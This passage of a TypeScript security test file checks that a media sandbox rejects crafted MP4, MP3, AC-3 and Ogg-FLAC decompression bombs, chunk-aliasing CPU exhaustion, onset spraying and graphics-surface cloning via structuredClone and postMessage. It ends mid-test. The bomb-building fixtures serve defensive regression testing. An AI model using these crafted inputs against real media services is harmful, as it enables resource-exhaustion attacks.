      makeMp4Box("mdia", concatBytes(makeMp4Box("mdhd", mdhdSmall), makeMp4Box("minf", makeMp4Box("stbl", makeMp4Box("stsd", stsdSmall))))),
    );
  const twoTrackMoov = makeMp4Box("moov", concatBytes(makeSmallFlacTrak(), makeSmallFlacTrak()));
  const twoFrames = concatBytes(goodFrame, goodFrame); // 2 * 4096 * 2ch = 16,384 samples total
  const twoTrackMp4 = concatBytes(ftyp, twoTrackMoov, makeMp4Box("mdat", twoFrames));
  // Budget = 20,000: combined 16,384 fits once, whereas scanning per track would double-count 32,768 > 20,000!
  const twoTrackOk = estimateEncodedAudioSamples(twoTrackMp4, 20_000, 48_000);
  assert.ok(
    twoTrackOk.ok && twoTrackOk.samples === 16_384,
    `two-track MP4-FLAC fitting budget must not double-count shared payload (got ${JSON.stringify(twoTrackOk)})`,
  );
  const twoTrackOver = estimateEncodedAudioSamples(twoTrackMp4, 15_000, 48_000);
  assert.equal(twoTrackOver.ok, false, `over-budget two-track MP4-FLAC must still be rejected (got ${JSON.stringify(twoTrackOver)})`);

  // Ogg-FLAC tail boundary test: a frame wholly inside the prior page's last 16 bytes + a frame spanning the boundary
  // must NOT double-count the tail frame near the sample budget.
  // Each 3000 Hz / 8ch / 4096-sample frame resamples to ceil(4096 * 16) * 8 = 524,288 samples (above 2-packet 1ch floor 131,072).
  const midFrame = makeFlacFrameHeader({ blockSize: 4096, srHz: 3000, channels: 8 });
  // Page 1 has one complete `midFrame` (inside the last 16 bytes) + first 4 bytes of a second `midFrame`.
  // Page 2 has the remaining bytes of the second `midFrame`. Total = exactly 2 * 524,288 = 1,048,576 (NOT 1,572,864!).
  const oggBoundaryExact = concatBytes(
    makeOggPage(3, 0x02, 0n, oggFlacBos),
    makeOggPage(3, 0x00, 4_096n, concatBytes(midFrame, midFrame.subarray(0, 4))),
    makeOggPage(3, 0x04, 8_192n, midFrame.subarray(4)),
  );
  const oggBoundaryOk = estimateEncodedAudioSamples(oggBoundaryExact, 1_200_000, 48_000);
  assert.ok(
    oggBoundaryOk.ok && oggBoundaryOk.samples === 1_048_576,
    `Ogg-FLAC tail frame must not be double-counted across page boundary (got ${JSON.stringify(oggBoundaryOk)})`,
  );
  const oggBoundaryOver = estimateEncodedAudioSamples(oggBoundaryExact, 900_000, 48_000);
  assert.equal(
    oggBoundaryOver.ok,
    false,
    `Ogg-FLAC boundary-spanning frames exceeding budget must still be rejected (got ${JSON.stringify(oggBoundaryOver)})`,
  );
});

test("estimateEncodedAudioSamples bounds stream-parsed MP4 audio (MP3/ESDS 0x69/0x6b, .mp3, ac-3, ec-3, bare mp4a) via stszBytes", () => {
  const u32 = (n: number) => new Uint8Array([(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255]);
  const enc = (s: string) => new TextEncoder().encode(s);
  const cat = (...parts: Uint8Array[]) => {
    const out = new Uint8Array(parts.reduce((s, p) => s + p.length, 0));
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const box = (type: string, body: Uint8Array) => cat(u32(8 + body.length), enc(type), body);
  const makeStreamMp4 = (fourcc: string, stszSampleBytes: number, esdsOti?: number) => {
    const entryHdr = new Uint8Array(28);
    entryHdr[7] = 1;
    entryHdr[17] = 2; // 2 channels
    entryHdr[24] = 0x5d;
    entryHdr[25] = 0xc0; // 24000 Hz
    const esds =
      esdsOti !== undefined
        ? box("esds", new Uint8Array([0, 0, 0, 0, 0x03, 19, 0, 1, 0, 0x04, 13, esdsOti, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]))
        : new Uint8Array(0);
    const stsd = box("stsd", cat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), box(fourcc, cat(entryHdr, esds))));
    const stts = box("stts", cat(u32(0), u32(1), u32(1), u32(576)));
    const stsz = box("stsz", cat(u32(0), u32(stszSampleBytes), u32(1)));
    const mdhd = box("mdhd", cat(u32(0), u32(0), u32(0), u32(24000), u32(576), u32(0)));
    const hdlr = box("hdlr", cat(u32(0), u32(0), enc("soun"), new Uint8Array(12)));
    return cat(
      box("ftyp", enc("isom\0\0\0\0isom")),
      box("moov", box("trak", box("mdia", cat(mdhd, hdlr, box("minf", box("stbl", cat(stsd, stts, stsz))))))),
    );
  };

  // Single oversized stsz sample (400 KB) carrying concatenated MPEG-2.5 frames must exceed the 32M sample budget.
  for (const [label, mp4] of [
    ["mp4a ESDS 0x6b", makeStreamMp4("mp4a", 400_000, 0x6b)],
    ["mp4a ESDS 0x69", makeStreamMp4("mp4a", 400_000, 0x69)],
    [".mp3 fourcc", makeStreamMp4(".mp3", 400_000)],
    ["bare mp4a without esds", makeStreamMp4("mp4a", 400_000)],
    ["ac-3 fourcc", makeStreamMp4("ac-3", 100_000)],
    ["ec-3 fourcc", makeStreamMp4("ec-3", 100_000)],
  ] as const) {
    const res = estimateEncodedAudioSamples(mp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
    assert.equal(res.ok, false, `${label} oversized single stsz sample must be rejected (got ${JSON.stringify(res)})`);
  }

  // Repro size: 4,800-byte single stsz sample (200 x 24B MPEG-2.5 frames) must estimate >= 450,000 (not 27,648).
  const smallMp3 = makeStreamMp4("mp4a", 4_800, 0x6b);
  const smallEst = estimateEncodedAudioSamples(smallMp3, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.ok(smallEst.ok && smallEst.samples >= 450_000, `expected conservative byte-rate estimate >= 450k, got ${JSON.stringify(smallEst)}`);

  // Real concatenated-frame MP3-in-MP4 bomb in mdat (1 stsz sample of 400 KB filled with 16,666 x 24B MPEG-2.5 24kHz frames).
  const mpeg25Frame24 = new Uint8Array(24);
  mpeg25Frame24[0] = 0xff;
  mpeg25Frame24[1] = 0xe3; // MPEG-2.5 Layer III, no CRC
  mpeg25Frame24[2] = 0x18; // bitrate index 1 (8 kbps), sampleRate index 2 (24 kHz? Wait: MPEG-2.5 idx 0=11025, 1=12000, 2=8000; use MPEG-2 24kHz = 0xf3, 0x14!)
  mpeg25Frame24[1] = 0xf3; // MPEG-2 Layer III, no CRC
  mpeg25Frame24[2] = 0x18; // bitrate idx 1 (8 kbps), sr idx 2 (16 kHz -> 36B); use sr idx 1 (24 kHz -> 24B = 0x14)
  mpeg25Frame24[2] = 0x14; // 8 kbps, 24 kHz -> frameSize = floor(72*8000/24000) = 24 bytes, 576 samples
  mpeg25Frame24[3] = 0x00; // stereo
  const bombMdat = new Uint8Array(16_666 * 24);
  for (let i = 0; i < 16_666; i++) bombMdat.set(mpeg25Frame24, i * 24);
  const realMp3Bomb = cat(makeStreamMp4("mp4a", bombMdat.length, 0x6b), box("mdat", bombMdat));
  assert.equal(
    estimateEncodedAudioSamples(realMp3Bomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok,
    false,
    "single-stsz MP3-in-MP4 containing 16,666 concatenated 24B MPEG-2 frames in mdat must be rejected",
  );

  // Legitimate 1-minute 128 kbps stereo 48 kHz MP3-in-MP4 (2,500 x 384B frames in mdat = 5,760,000 samples) must PASS.
  const mp3Frame384 = new Uint8Array(384);
  mp3Frame384[0] = 0xff;
  mp3Frame384[1] = 0xfb; // MPEG-1 Layer III, no CRC
  mp3Frame384[2] = 0x94; // 128 kbps (idx 9), 48 kHz (idx 1) -> floor(144*128000/48000) = 384 bytes
  mp3Frame384[3] = 0x00; // stereo
  const mp3MinuteMdat = new Uint8Array(2500 * 384);
  for (let i = 0; i < 2500; i++) mp3MinuteMdat.set(mp3Frame384, i * 384);
  const makeRealisticStreamMp4 = (
    fourcc: string,
    srHz: number,
    ch: number,
    frameBytes: number,
    frameCount: number,
    spp: number,
    mdatBody: Uint8Array,
    esdsOti?: number,
    extraTrailingBox?: { type: string; body: Uint8Array; pointStcoToExtra?: boolean },
  ) => {
    const entryHdr = new Uint8Array(28);
    entryHdr[7] = 1;
    entryHdr[17] = ch;
    entryHdr[24] = (srHz >>> 8) & 0xff;
    entryHdr[25] = srHz & 0xff;
    const esds =
      esdsOti !== undefined
        ? box("esds", new Uint8Array([0, 0, 0, 0, 0x03, 19, 0, 1, 0, 0x04, 13, esdsOti, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]))
        : new Uint8Array(0);
    const stsd = box("stsd", cat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), box(fourcc, cat(entryHdr, esds))));
    const stts = box("stts", cat(u32(0), u32(1), u32(frameCount), u32(spp)));
    const stsz = box("stsz", cat(u32(0), u32(frameBytes), u32(frameCount)));
    const stsc = box("stsc", cat(u32(0), u32(1), u32(1), u32(frameCount), u32(1)));
    const ftyp = box("ftyp", enc("isom\0\0\0\0isom"));
    const buildMoov = (chunkOffset: number) => {
      const stco = box("stco", cat(u32(0), u32(1), u32(chunkOffset)));
      const mdhd = box("mdhd", cat(u32(0), u32(0), u32(0), u32(srHz), u32(frameCount * spp), u32(0)));
      const hdlr = box("hdlr", cat(u32(0), u32(0), enc("soun"), new Uint8Array(12)));
      return box("moov", box("trak", box("mdia", cat(mdhd, hdlr, box("minf", box("stbl", cat(stsd, stts, stsc, stsz, stco)))))));
    };
    const dummyMoov = buildMoov(0);
    const mdatBox = box("mdat", mdatBody);
    const mdatPayloadOffset = ftyp.length + dummyMoov.length + 8;
    const extraPayloadOffset = ftyp.length + dummyMoov.length + mdatBox.length + 8;
    const finalMoov = buildMoov(extraTrailingBox?.pointStcoToExtra ? extraPayloadOffset : mdatPayloadOffset);
    return extraTrailingBox
      ? cat(ftyp, finalMoov, mdatBox, box(extraTrailingBox.type, extraTrailingBox.body))
      : cat(ftyp, finalMoov, mdatBox);
  };
  const validMp3Minute = makeRealisticStreamMp4("mp4a", 48000, 2, 384, 2500, 1152, mp3MinuteMdat, 0x6b);
  const validMp3Est = estimateEncodedAudioSamples(validMp3Minute, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.ok(
    validMp3Est.ok && validMp3Est.samples === 2500 * 1152 * 2,
    `valid 1-minute 128 kbps stereo MP3-in-MP4 must pass with 5.76M samples, got ${JSON.stringify(validMp3Est)}`,
  );

  // Security regression: decoy valid 128 kbps frames in `mdat` while track `stco` points into a `free` box
  // holding concatenated 24-byte MPEG-2 frames MUST NOT pass via `mdat` decoy frames (must reject!).
  const freeBombMdat = new Uint8Array(2500 * 384); // same byte length as mp3MinuteMdat (960,000 bytes)
  const framesIn960k = Math.floor(freeBombMdat.length / 24); // 40,000 x 24B frames -> > 92M samples
  for (let i = 0; i < framesIn960k; i++) freeBombMdat.set(mpeg25Frame24, i * 24);
  const decoyMdatFreeBomb = makeRealisticStreamMp4("mp4a", 48000, 2, 384, 2500, 1152, mp3MinuteMdat, 0x6b, {
    type: "free",
    body: freeBombMdat,
    pointStcoToExtra: true,
  });
  assert.equal(
    estimateEncodedAudioSamples(decoyMdatFreeBomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok,
    false,
    "decoy frames in mdat must not verify a track whose stco points into a free-box bomb",
  );

  // Security regression: valid frames in `mdat` outside a track's chunk offsets (track without stco/stsc)
  // must NOT verify or lower that track's conservative estimate.
  const noStcoWithDecoyMdat = cat(makeStreamMp4("mp4a", 400_000, 0x6b), box("mdat", mp3MinuteMdat));
  assert.equal(
    estimateEncodedAudioSamples(noStcoWithDecoyMdat, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok,
    false,
    "unrelated mdat frames must not satisfy track verification when chunk offsets are absent",
  );

  // Security regression: chunk aliasing (1000 stco entries all pointing to the same 960B chunk of 40 x 24B frames)
  // must count every aliased chunk and reject.
  const oneAliasChunk = new Uint8Array(40 * 24); // 960 bytes = 40 x 24B frames -> 92,160 samples per chunk
  for (let i = 0; i < 40; i++) oneAliasChunk.set(mpeg25Frame24, i * 24);
  const aliasEntryHdr = new Uint8Array(28);
  aliasEntryHdr[7] = 1;
  aliasEntryHdr[17] = 2;
  aliasEntryHdr[24] = 0x5d;
  aliasEntryHdr[25] = 0xc0;
  const aliasEsds = box("esds", new Uint8Array([0, 0, 0, 0, 0x03, 19, 0, 1, 0, 0x04, 13, 0x6b, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]));
  const aliasStsd = box("stsd", cat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), box("mp4a", cat(aliasEntryHdr, aliasEsds))));
  const aliasStts = box("stts", cat(u32(0), u32(1), u32(500), u32(576)));
  const aliasStsz = box("stsz", cat(u32(0), u32(960), u32(500)));
  const aliasStsc = box("stsc", cat(u32(0), u32(1), u32(1), u32(1), u32(1)));
  const aliasFtyp = box("ftyp", enc("isom\0\0\0\0isom"));
  const buildAliasMoov = (chunkOffset: number) => {
    const offs: Uint8Array[] = [u32(0), u32(500)];
    for (let i = 0; i < 500; i++) offs.push(u32(chunkOffset));
    const aliasStco = box("stco", cat(...offs));
    const mdhd = box("mdhd", cat(u32(0), u32(0), u32(0), u32(24000), u32(500 * 576), u32(0)));
    const hdlr = box("hdlr", cat(u32(0), u32(0), enc("soun"), new Uint8Array(12)));
    return box("moov", box("trak", box("mdia", cat(mdhd, hdlr, box("minf", box("stbl", cat(aliasStsd, aliasStts, aliasStsc, aliasStsz, aliasStco)))))));
  };
  const aliasDummyMoov = buildAliasMoov(0);
  const aliasMp4 = cat(aliasFtyp, buildAliasMoov(aliasFtyp.length + aliasDummyMoov.length + 8), box("mdat", oneAliasChunk));
  assert.equal(
    estimateEncodedAudioSamples(aliasMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok,
    false,
    "aliased stco chunks pointing to the same high-expansion frames must be counted per chunk and rejected",
  );

  // Security regression: 10,000 aliased stco chunks pointing to the same 16 KiB zero-filled mdat
  // (160 MiB virtual stream bytes in a ~56 KiB MP4) must fail closed in O(1)/O(chunks) without
  // scanning > file.length bytes (preventing synchronous CPU DoS).
  const zeroChunk = new Uint8Array(16_384);
  const zeroChunkCount = 10_000;
  const zeroStts = box("stts", cat(u32(0), u32(1), u32(zeroChunkCount), u32(1152)));
  const zeroStsz = box("stsz", cat(u32(0), u32(zeroChunk.length), u32(zeroChunkCount)));
  const zeroStsc = box("stsc", cat(u32(0), u32(1), u32(1), u32(1), u32(1)));
  const buildZeroAliasMoov = (chunkOffset: number) => {
    const offs = new Uint8Array(8 + zeroChunkCount * 4);
    const dv = new DataView(offs.buffer);
    dv.setUint32(4, zeroChunkCount, false);
    for (let i = 0; i < zeroChunkCount; i++) dv.setUint32(8 + i * 4, chunkOffset, false);
    const stco = box("stco", offs);
    const mdhd = box("mdhd", cat(u32(0), u32(0), u32(0), u32(48000), u32(zeroChunkCount * 1152), u32(0)));
    const hdlr = box("hdlr", cat(u32(0), u32(0), enc("soun"), new Uint8Array(12)));
    return box("moov", box("trak", box("mdia", cat(mdhd, hdlr, box("minf", box("stbl", cat(aliasStsd, zeroStts, zeroStsc, zeroStsz, stco)))))));
  };
  const zeroDummyMoov = buildZeroAliasMoov(0);
  const zeroAliasMp4 = cat(aliasFtyp, buildZeroAliasMoov(aliasFtyp.length + zeroDummyMoov.length + 8), box("mdat", zeroChunk));
  const t0Alias = performance.now();
  const zeroAliasEst = estimateEncodedAudioSamples(zeroAliasMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  const aliasElapsedMs = performance.now() - t0Alias;
  assert.equal(zeroAliasEst.ok, false, "aliased zero-filled stco chunks exceeding file size must be rejected");
  assert.ok(aliasElapsedMs < 500, `aliased zero-filled MP4 scan must stay fast (< 500ms), took ${aliasElapsedMs.toFixed(1)}ms`);

  // Legitimate 1-minute 384 kbps 5.1 48 kHz AC-3-in-MP4 (1,875 x 1,536B frames = 17,280,000 samples) must PASS.
  const ac3Frame1536 = new Uint8Array(1536);
  ac3Frame1536[0] = 0x0b;
  ac3Frame1536[1] = 0x77;
  ac3Frame1536[4] = 28; // fscod=0 (48 kHz), frmsizecod=28 (384 kbps -> 768 words = 1536 bytes)
  ac3Frame1536[5] = 8 << 3; // bsid=8 (standard AC-3)
  ac3Frame1536[6] = 7 << 5; // acmod=7 (5 channels + LFE <= 6)
  const ac3MinuteMdat = new Uint8Array(1875 * 1536);
  for (let i = 0; i < 1875; i++) ac3MinuteMdat.set(ac3Frame1536, i * 1536);
  const validAc3Minute = makeRealisticStreamMp4("ac-3", 48000, 6, 1536, 1875, 1536, ac3MinuteMdat);
  const validAc3Est = estimateEncodedAudioSamples(validAc3Minute, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.ok(
    validAc3Est.ok && validAc3Est.samples === 1875 * 1536 * 6,
    `valid 1-minute 384 kbps 5.1 AC-3-in-MP4 must pass with 17.28M samples, got ${JSON.stringify(validAc3Est)}`,
  );

  // Legitimate 1-minute 256 kbps 5.1 48 kHz E-AC-3-in-MP4 (1,875 x 1,024B frames = 17,280,000 samples) must PASS.
  const eac3Frame1024 = new Uint8Array(1024);
  eac3Frame1024[0] = 0x0b;
  eac3Frame1024[1] = 0x77;
  // frmsiz = 511 -> (511 + 1) * 2 = 1024 bytes -> 0x01, 0xff
  eac3Frame1024[2] = 0x01;
  eac3Frame1024[3] = 0xff;
  // fscod=0 (48 kHz), numblkscod=3 (6 blocks = 1536 samples), acmod=7 (5 ch), lfeon=1 -> 6 ch
  eac3Frame1024[4] = (0 << 6) | (3 << 4) | (7 << 1) | 1;
  eac3Frame1024[5] = 16 << 3; // bsid=16 (E-AC-3)
  const eac3MinuteMdat = new Uint8Array(1875 * 1024);
  for (let i = 0; i < 1875; i++) eac3MinuteMdat.set(eac3Frame1024, i * 1024);
  const validEac3Minute = makeRealisticStreamMp4("ec-3", 48000, 6, 1024, 1875, 1536, eac3MinuteMdat);
  const validEac3Est = estimateEncodedAudioSamples(validEac3Minute, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.ok(
    validEac3Est.ok && validEac3Est.samples === 1875 * 1536 * 6,
    `valid 1-minute 256 kbps 5.1 E-AC-3-in-MP4 must pass with 17.28M samples, got ${JSON.stringify(validEac3Est)}`,
  );

  // Legitimate single-frame AAC-in-MP4 (ESDS 0x40 with ASC) with a normal packet size still succeeds.
  const aacEsds = box(
    "esds",
    new Uint8Array([0, 0, 0, 0, 0x03, 23, 0, 1, 0, 0x04, 17, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0x05, 2, 0x11, 0x90]),
  );
  const aacHdr = new Uint8Array(28);
  aacHdr[7] = 1;
  aacHdr[17] = 2;
  aacHdr[24] = 0xbb;
  aacHdr[25] = 0x80; // 48000 Hz
  const aacMp4 = cat(
    box("ftyp", enc("isom\0\0\0\0isom")),
    box(
      "moov",
      box(
        "trak",
        box(
          "mdia",
          cat(
            box("mdhd", cat(u32(0), u32(0), u32(0), u32(48000), u32(10240), u32(0))),
            box("hdlr", cat(u32(0), u32(0), enc("soun"), new Uint8Array(12))),
            box(
              "minf",
              box(
                "stbl",
                cat(
                  box("stsd", cat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), box("mp4a", cat(aacHdr, aacEsds)))),
                  box("stts", cat(u32(0), u32(1), u32(10), u32(1024))),
                  box("stsz", cat(u32(0), u32(400), u32(10))),
                ),
              ),
            ),
          ),
        ),
      ),
    ),
  );
  const aacEst = estimateEncodedAudioSamples(aacMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.ok(aacEst.ok && aacEst.samples === 20_480, `valid AAC MP4 should estimate 20480 samples, got ${JSON.stringify(aacEst)}`);
});

test("createLiveCycleOnsetTracker rejects out-of-window whole.begin cycle spraying and bounds tracked cycles", () => {
  const tracker = createLiveCycleOnsetTracker(4096);
  // Legitimate onsets within [start, end) are accepted and deduplicated across overlapping ticks.
  const validHaps = [
    { whole: { begin: 0.25 }, hasOnset: () => true },
    { whole: { begin: 0.5 }, hasOnset: () => true },
  ];
  assert.equal(tracker.recordTick(0.1, validHaps, 256, 0.6), true);
  assert.equal(tracker.recordTick(0.2, validHaps, 256, 0.7), true);
  assert.equal(tracker.cycleTotal(0), 2);

  // Far-future onset bucket spray must fail closed instead of growing cycles unboundedly or evading the 4096 cap.
  const sprayHaps = Array.from({ length: 10 }, (_, i) => ({
    whole: { begin: 1000 + i },
    hasOnset: () => true,
  }));
  assert.equal(tracker.recordTick(0.2, sprayHaps, 256, 0.7), false, "far-future whole.begin must be rejected");
  assert.ok(tracker.trackedCycles() <= 4, `trackedCycles must stay bounded, got ${tracker.trackedCycles()}`);

  // Far-past onset bucket with hasOnset() === true must also fail closed.
  const pastSpray = [{ whole: { begin: -50 }, hasOnset: () => true }];
  assert.equal(tracker.recordTick(10.0, pastSpray, 256, 10.5), false, "far-past onset whole.begin must be rejected");

  // Multi-cycle queryArc(0, 16) must accept valid onsets throughout the full requested window (e.g. cycle 6)
  // while still rejecting onsets outside [start - 1, end + 1].
  const multiTracker = createLiveCycleOnsetTracker(4096);
  const multiCycleHaps = [
    { whole: { begin: 0.5 }, hasOnset: () => true },
    { whole: { begin: 6.25 }, hasOnset: () => true },
    { whole: { begin: 15.75 }, hasOnset: () => true },
  ];
  assert.equal(multiTracker.recordTick(0, multiCycleHaps, 256, 16), true, "valid multi-cycle onsets inside [0, 16) must be accepted");
  assert.equal(multiTracker.cycleTotal(6), 1);
  assert.equal(
    multiTracker.recordTick(0, [{ whole: { begin: 50 }, hasOnset: () => true }], 256, 16),
    false,
    "onset outside [0, 16) window must still be rejected",
  );
});

test("graphics sandbox blocks MessageChannel and prevents graphics-surface cloning/transfer via structuredClone and postMessage", async () => {
  assert.ok(DEFAULT_BLOCKED_GLOBALS.includes("MessageChannel"), "DEFAULT_BLOCKED_GLOBALS must block MessageChannel");

  // Run installGraphicsAllocationGuards in a clean Node child with fake ImageBitmap, OffscreenCanvas,
  // ImageData, MessagePort, structuredClone, and postMessage to verify clone/transfer blocking & TOCTOU immunity.
  const probeOut = execFileSync(
    process.execPath,
    [
      "--input-type=module",
      "--experimental-strip-types",
      "-e",
      `
      let closedCount = 0;
      const bmBrand = new WeakSet();
      const ocBrand = new WeakSet();
      const idBrand = new WeakSet();
      class FakeImageBitmap {
        constructor(w, h) { this._w = w; this._h = h; bmBrand.add(this); }
        get width() { if (!bmBrand.has(this)) throw new TypeError("bad"); return this._w; }
        get height() { if (!bmBrand.has(this)) throw new TypeError("bad"); return this._h; }
        close() { if (!bmBrand.has(this)) throw new TypeError("bad"); closedCount++; this._w = 0; this._h = 0; }
      }
      class FakeOffscreenCanvas {
        constructor(w, h) { this._w = w; this._h = h; ocBrand.add(this); }
        get width() { if (!ocBrand.has(this)) throw new TypeError("bad"); return this._w; }
        set width(v) { if (!ocBrand.has(this)) throw new TypeError("bad"); this._w = v; }
        get height() { if (!ocBrand.has(this)) throw new TypeError("bad"); return this._h; }
        set height(v) { if (!ocBrand.has(this)) throw new TypeError("bad"); this._h = v; }
        transferToImageBitmap() { return new FakeImageBitmap(this._w, this._h); }
      }
      class FakeImageData {
        constructor(w, h) { this._w = w; this._h = h; idBrand.add(this); }
        get width() { if (!idBrand.has(this)) throw new TypeError("bad"); return this._w; }
        get height() { if (!idBrand.has(this)) throw new TypeError("bad"); return this._h; }
      }
      const portCalls = [];
      class FakeMessagePort {
        constructor(label = "p") { this.label = label; this.transferred = false; }
        postMessage(msg, transfer) { portCalls.push({ msg, transfer }); }
      }
      const winCalls = [];
      globalThis.postMessage = function(msg, targetOrigin, transfer) { winCalls.push({ msg, targetOrigin, transfer }); };
      globalThis.ImageBitmap = FakeImageBitmap;
      globalThis.OffscreenCanvas = FakeOffscreenCanvas;
      globalThis.ImageData = FakeImageData;
      globalThis.MessagePort = FakeMessagePort;
      const { types: utilTypes } = await import("node:util");
      const realStructuredClone = globalThis.structuredClone;
      globalThis.structuredClone = function nativeClone(val, opts) {
        const transferSet = new Set(opts && opts.transfer ? opts.transfer : []);
        const transferredMap = new Map();
        if (opts && opts.transfer && opts.transfer.length > 0) {
          realStructuredClone(null, { transfer: opts.transfer.filter((x) => x instanceof ArrayBuffer) });
          for (const t of opts.transfer) {
            if (t instanceof FakeMessagePort) {
              if (t.transferred) throw new DOMException("Port already transferred", "DataCloneError");
              t.transferred = true;
              transferredMap.set(t, new FakeMessagePort(t.label + ":transferred"));
            }
          }
        }
        const seen = new WeakMap();
        const work = [];
        const cloneNode = (v) => {
          if (typeof v === "function" || typeof v === "symbol") {
            throw new DOMException("Function/Symbol could not be cloned", "DataCloneError");
          }
          if (!v || typeof v !== "object") return v;
          if (utilTypes.isProxy(v)) {
            throw new DOMException("Proxy could not be cloned", "DataCloneError");
          }
          if (seen.has(v)) return seen.get(v);
          if (v instanceof FakeMessagePort) {
            if (!transferSet.has(v)) throw new DOMException("MessagePort must be in transfer list", "DataCloneError");
            return transferredMap.get(v);
          }
          if (v instanceof FakeImageBitmap) return new FakeImageBitmap(v.width, v.height);
          if (v instanceof FakeOffscreenCanvas) return new FakeOffscreenCanvas(v.width, v.height);
          if (v instanceof FakeImageData) return new FakeImageData(v.width, v.height);
          if (v instanceof ArrayBuffer) return v.slice(0);
          if (ArrayBuffer.isView(v)) return new Uint8Array(v.buffer.slice(v.byteOffset, v.byteOffset + v.byteLength));
          if (v instanceof Error) {
            const e = new Error(v.message);
            seen.set(v, e);
            if ("cause" in v) work.push({ kind: "cause", src: v, dst: e });
            return e;
          }
          if (Array.isArray(v)) {
            const arr = [];
            seen.set(v, arr);
            for (let i = v.length - 1; i >= 0; i--) work.push({ kind: "arr", src: v, dst: arr, idx: i });
            return arr;
          }
          const out = {};
          seen.set(v, out);
          const keys = Object.keys(v);
          for (let i = keys.length - 1; i >= 0; i--) work.push({ kind: "obj", src: v, dst: out, key: keys[i] });
          return out;
        };
        const rootOut = cloneNode(val);
        while (work.length > 0) {
          const item = work.pop();
          if (item.kind === "cause") {
            Object.defineProperty(item.dst, "cause", { value: cloneNode(item.src.cause), writable: true, configurable: true, enumerable: false });
          } else if (item.kind === "arr") {
            item.dst[item.idx] = cloneNode(item.src[item.idx]);
          } else {
            item.dst[item.key] = cloneNode(item.src[item.key]);
          }
        }
        return rootOut;
      };
      const { installGraphicsAllocationGuards } = await import("./shared/graphics-budget.ts");
      installGraphicsAllocationGuards();
      const oc = new OffscreenCanvas(100, 100);
      const bm = oc.transferToImageBitmap();
      const id = new ImageData(10, 10);
      const mustThrow = (fn, name) => {
        try { fn(); throw new Error(name + " did not throw"); }
        catch (e) { if (!(e instanceof RangeError)) throw new Error(name + " threw wrong error: " + e); }
      };
      mustThrow(() => structuredClone(bm), "structuredClone(bm)");
      mustThrow(() => structuredClone({ nested: [bm] }), "structuredClone(nested bm)");
      mustThrow(() => structuredClone({ a: 1 }, { transfer: [bm] }), "structuredClone(transfer bm)");
      mustThrow(() => structuredClone(oc), "structuredClone(oc)");
      mustThrow(() => structuredClone(id), "structuredClone(id)");
      // Getter TOCTOU: returns ImageBitmap inside structuredClone; cloned bitmap must be closed & rejected.
      let calls = 0;
      const toctou = { get x() { calls++; return bm; } };
      mustThrow(() => structuredClone(toctou), "structuredClone(toctou)");
      const port = new MessagePort("host");
      mustThrow(() => port.postMessage({ bm }), "MessagePort.postMessage(bm)");
      mustThrow(() => port.postMessage({ ok: 1 }, [bm]), "MessagePort.postMessage(transfer bm)");
      // Rejected MessagePort / window.postMessage / structuredClone must NOT detach caller transferables.
      const keepPortBuf = new ArrayBuffer(16);
      mustThrow(() => port.postMessage({ bm, buf: keepPortBuf }, [keepPortBuf]), "MessagePort.postMessage(bm + transfer buf)");
      if (keepPortBuf.byteLength !== 16) throw new Error("rejected MessagePort.postMessage detached caller buffer");
      if (portCalls.length !== 0) throw new Error("rejected MessagePort.postMessage delivered message");
      const keepWinBuf = new ArrayBuffer(16);
      mustThrow(() => globalThis.postMessage({ bm, buf: keepWinBuf }, "*", [keepWinBuf]), "window.postMessage(bm + transfer buf)");
      if (keepWinBuf.byteLength !== 16) throw new Error("rejected window.postMessage detached caller buffer");
      const keepScBuf = new ArrayBuffer(16);
      mustThrow(() => structuredClone({ bm, buf: keepScBuf }, { transfer: [keepScBuf] }), "structuredClone(bm + transfer buf)");
      if (keepScBuf.byteLength !== 16) throw new Error("rejected structuredClone detached caller buffer");
      // Rejected MessagePort transfer with graphics surface must leave the MessagePort un-transferred.
      const keepPort = new MessagePort("keep");
      mustThrow(() => port.postMessage({ bm, p: keepPort }, [keepPort]), "MessagePort.postMessage(bm + transfer port)");
      if (keepPort.transferred) throw new Error("rejected MessagePort.postMessage detached caller MessagePort");
      // Getter returning blocked graphics surface with [port, buf] transfer must reject BEFORE detaching either.
      const keepGetterPort = new MessagePort("keepGetter");
      const keepGetterBuf = new ArrayBuffer(16);
      mustThrow(
        () => port.postMessage({ p: keepGetterPort, buf: keepGetterBuf, get x() { return id; } }, [keepGetterPort, keepGetterBuf]),
        "MessagePort.postMessage(getter id + transfer port/buf)",
      );
      if (keepGetterPort.transferred || keepGetterBuf.byteLength !== 16) {
        throw new Error("rejected getter payload detached caller MessagePort or ArrayBuffer");
      }
      // Getter TOCTOU with non-ArrayBuffer transfer: getter switching from benign (1) on call 1 to ImageData on call 2
      // must be evaluated ONLY ONCE during snapshot materialization so ImageData can never sneak into the clone.
      let toctouTransferCalls = 0;
      const toctouPort = new MessagePort("toctou");
      const toctouRes = structuredClone(
        { p: toctouPort, get x() { return ++toctouTransferCalls > 1 ? id : 1; } },
        { transfer: [toctouPort] },
      );
      if (toctouTransferCalls !== 1 || toctouRes.x !== 1 || !toctouPort.transferred) {
        throw new Error("getter TOCTOU with non-ArrayBuffer transfer evaluated getter more than once: calls=" + toctouTransferCalls);
      }
      // Error.cause (non-enumerable) carrying a graphics surface must be caught and closed.
